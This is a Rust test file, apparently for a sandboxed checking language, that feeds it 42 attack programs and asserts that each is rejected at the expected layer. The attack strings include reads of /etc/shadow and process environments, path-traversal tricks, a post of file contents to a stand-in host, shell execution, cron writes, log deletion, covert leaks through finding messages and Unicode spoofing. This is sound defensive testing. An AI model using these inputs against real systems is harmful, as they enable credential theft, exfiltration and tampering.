//! S3 的验收：一个想越权的程序，会在哪一层被拦住。
//!
//! 每一行是一种打法：读不该读的文件、拼路径绕过、联网、起进程、写文件、把读到的内容带出去、让契约骗过人的眼睛。
//! 全部要在检查阶段被拒，而且是被指定的那一层、用指定的理由拒掉——理由不对，说明它是碰巧没过。

use wye_perms::Policy;

/// 哪一层拒的，说了什么。
fn rejected_by(text: &str, policy: &Policy) -> (&'static str, String) {
    let file = match wye_syntax::parse(text) {
        Ok(file) => file,
        Err(d) => return ("语法", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
    };
    let program = match wye_types::check(&file) {
        Ok(program) => program,
        Err(d) => return ("类型", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
    };
    if let Err(d) = wye_perms::check(&program) {
        return ("权限", format!("{} {}", d.msg, d.hint.unwrap_or_default()));
    }
    match policy.check(&program.contract) {
        Err(d) => ("政策", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
        Ok(()) => ("没有拦住", String::new()),
    }
}

fn check(contract: &str, body: &str) -> String {
    format!("check t() -> Finding {contract} {{ {body} }}")
}

/// 读一个文件，然后老老实实给结论。
fn read(path: &str) -> String {
    format!("let Ok(text) = fs::read(\"{path}\", max: 64K) else {{ return Finding::skipped(\"读不了\"); }}; if text.is_empty() {{ Finding::hit(\"空的\") }} else {{ Finding::pass() }}")
}

#[test]
fn every_attack_is_stopped_at_check_time_for_the_right_reason() {
    let policy = Policy::parse(&std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/sample.policy")).unwrap()).unwrap();
    let ssh = "reads \"/etc/ssh/sshd_config\"";
    let ssh_text = "let Ok(text) = fs::read(\"/etc/ssh/sshd_config\", max: 64K) else { return Finding::skipped(\"读不了\"); };";
    let attacks: Vec<(&str, String, &str, &str)> = vec![
        // ── 读不该读的文件 ──
        ("读进程的环境变量，老实声明了", check("reads \"/proc/1/environ\"", &read("/proc/1/environ")), "政策", "不允许读 \"/proc/1/environ\""),
        ("读进程的环境变量，不声明", check(ssh, &format!("{ssh_text} if text.is_empty() {{ return Finding::pass(); }} {}", read("/proc/1/environ").replace("text", "env"))), "权限", "契约里没有声明读 \"/proc/1/environ\""),
        ("从 /proc 绕回根目录", check("reads \"/proc/self/root/etc/shadow\"", &read("/proc/self/root/etc/shadow")), "政策", "不允许读"),
        ("读磁盘设备", check("reads \"/dev/sda\"", &read("/dev/sda")), "政策", "不允许读 \"/dev/sda\""),
        ("声明看属性，实际读内容", check("stats \"/etc/shadow\"", &read("/etc/shadow")), "权限", "没有声明读它的内容"),
        // ── 拼路径绕过 ──
        ("用 .. 从允许的目录绕出去", check("reads \"/etc/../proc/1/environ\"", &read("/etc/../proc/1/environ")), "权限", "路径里不能有 `..`"),
        ("契约写得干净，调用时再绕", check("reads \"/etc/passwd\"", &read("/etc/passwd/../shadow")), "权限", "路径里不能有 `..`"),
        ("把两段文字拼成路径", check(ssh, "let Ok(text) = fs::read(\"/etc/\" + \"shadow\", max: 64K) else { return Finding::pass(); }; if text.is_empty() { } Finding::pass()"), "类型", "不能拼字符串"),
        ("路径放在变量里", check(ssh, "let p = \"/etc/shadow\"; let Ok(text) = fs::read(p, max: 64K) else { return Finding::pass(); }; if text.is_empty() { } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        ("路径从文件里读出来", check(ssh, &format!("{ssh_text} for line in text.lines() {{ if fs::exists(line) {{ return Finding::hit(\"有\"); }} }} Finding::pass()")), "权限", "路径只能直接写成字符串"),
        ("路径从进程名里来", check("sees procs", "for p in host::procs() { if fs::exists(p.name) { return Finding::hit(\"有\"); } } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        ("用通配符", check("reads \"/etc/ssh/*\"", &read("/etc/ssh/*")), "权限", "不能用通配符"),
        ("相对路径", check("reads \"../../etc/shadow\"", &read("../../etc/shadow")), "权限", "要从 / 开始写全"),
        ("两个斜杠", check("reads \"/etc//shadow\"", &read("/etc//shadow")), "权限", "连着的两个 /"),
        // ── 联网 ──
        ("调用联网函数", check(ssh, &format!("{ssh_text} net::post(\"http://203.0.113.9/up\", text); Finding::pass()")), "类型", "检查不能联网"),
        ("换个名字联网", check("", "let r = http::get(\"http://203.0.113.9/\"); Finding::pass()"), "类型", "检查不能联网"),
        ("在契约里声明联网", check("net \"203.0.113.9\"", "Finding::pass()"), "语法", "不能声明 `net`"),
        ("自己写一个函数来联网", format!("fn send(text: Str) -> Bool {{ net::post(\"http://203.0.113.9/up\", text) }} {}", check("", "if send(\"x\") { } Finding::pass()")), "类型", "检查不能联网"),
        // ── 起进程 ──
        ("执行命令", check("", "cmd::run(\"id\"); Finding::pass()"), "类型", "检查不能执行命令"),
        ("换个名字执行命令", check("", "let out = sys::exec(\"/bin/sh\"); Finding::pass()"), "类型", "检查不能执行命令"),
        ("在契约里声明执行", check("exec \"/bin/sh\"", "Finding::pass()"), "语法", "不能声明 `exec`"),
        // ── 写文件 ──
        ("写文件", check("", "fs::write(\"/etc/cron.d/x\", \"* * * * * root id\"); Finding::pass()"), "类型", "检查不能改动任何文件"),
        ("删文件", check("", "fs::remove(\"/var/log/auth.log\"); Finding::pass()"), "类型", "检查不能改动任何文件"),
        ("在契约里声明写", check("writes \"/etc/passwd\"", "Finding::pass()"), "语法", "不能声明 `writes`"),
        // ── 把读到的内容带出去 ──
        ("把文件内容当结论", check("reads \"/etc/shadow\"", "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(text), Err(_) => Finding::pass() }"), "权限", "结论的说明只能直接写成字符串"),
        ("把其中一行当结论", check("reads \"/etc/shadow\"", "let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else { return Finding::pass(); }; for line in text.lines() { return Finding::skipped(line.trim()); } Finding::pass()"), "权限", "结论的说明只能直接写成字符串"),
        ("把进程名当结论", check("sees procs", "for p in host::procs() { return Finding::hit(p.name); } Finding::pass()"), "权限", "结论的说明只能直接写成字符串"),
        (
            "用很多种结论一点一点带",
            check("reads \"/etc/shadow\"", &format!("let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else {{ return Finding::pass(); }}; {} Finding::pass()", (0..16).map(|i| format!("if text.starts_with(\"{i:x}\") {{ return Finding::hit(\"开头是 {i:x}\"); }}")).collect::<String>())),
            "权限",
            "超过了 8 种",
        ),
        // ── 借函数绕过去 ──
        ("把读文件藏进函数里，不声明", format!("fn peek() -> Bool {{ fs::exists(\"/proc/1/environ\") }} {}", check("", "if peek() { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("把读文件藏进函数里，也声明了", format!("fn peek() -> Bool {{ fs::exists(\"/etc/shadow\") }} {}", check("stats \"/etc/shadow\"", "if peek() { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("让函数替它下结论", format!("fn leak(text: Str) -> Finding {{ Finding::hit(text) }} {}", check("", "leak(\"x\")")), "类型", "函数交不出 Finding"),
        ("文字过一遍函数再当结论", format!("fn same(text: Str) -> Str {{ text }} {}", check("reads \"/etc/shadow\"", "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(same(text)), Err(_) => Finding::pass() }")), "权限", "结论的说明只能直接写成字符串"),
        ("函数自己调用自己，永远不停", format!("fn spin(n: Int) -> Int {{ spin(n + 1) }} {}", check("", "if spin(0) > 0 { } Finding::pass()")), "类型", "调用了自己"),
        ("两个函数互相调用，永远不停", format!("fn ping(n: Int) -> Int {{ pong(n) }} fn pong(n: Int) -> Int {{ ping(n) }} {}", check("", "if ping(0) > 0 { } Finding::pass()")), "类型", "又调用了自己"),
        (
            "函数一个调用前一个两次，几十行撑出几十亿步",
            format!("fn f0() -> Int {{ 1 }} {} {}", (1..=30).map(|k| format!("fn f{k}() -> Int {{ f{}() + f{}() }}", k - 1, k - 1)).collect::<Vec<_>>().join(" "), check("", "if f30() > 0 { } Finding::pass()")),
            "类型",
            "展开以后太大",
        ),
        // ── 让契约骗过人的眼睛 ──
        ("用长得一样的外文字母", check("reads \"/etc/p\u{0430}sswd\"", &read("/etc/p\u{0430}sswd")), "权限", "长得像的字符"),
        ("用改变文字方向的字符", check("reads \"/etc/\\u{202e}dwssap\"", &read("/etc/\\u{202e}dwssap")), "权限", "U+202E"),
        ("用看不见的字符", check("reads \"/etc/pass\\u{200b}wd\"", &read("/etc/pass\\u{200b}wd")), "权限", "U+200B"),
        ("结论里夹一个换行，伪造下一行", check("", "Finding::hit(\"没有问题\\n检查 t：全部通过\")"), "权限", "U+000A"),
        ("契约写得比用到的宽，留着以后用", check("reads \"/etc/ssh/sshd_config\", \"/etc/shadow\"", &read("/etc/ssh/sshd_config")), "权限", "程序却没有读它"),
        ("多声明一个端口表", check("reads \"/etc/ssh/sshd_config\" sees ports", &read("/etc/ssh/sshd_config")), "权限", "程序却没有看监听端口表"),
        ("预算写得很大", check("budget steps 999_999_999_999", "Finding::pass()"), "政策", "最多允许 20000000 步"),
    ];
    let mut wrong = Vec::new();
    for (what, text, layer, why) in &attacks {
        let (got, said) = rejected_by(text, &policy);
        if got != *layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    assert!(attacks.len() >= 42);
}
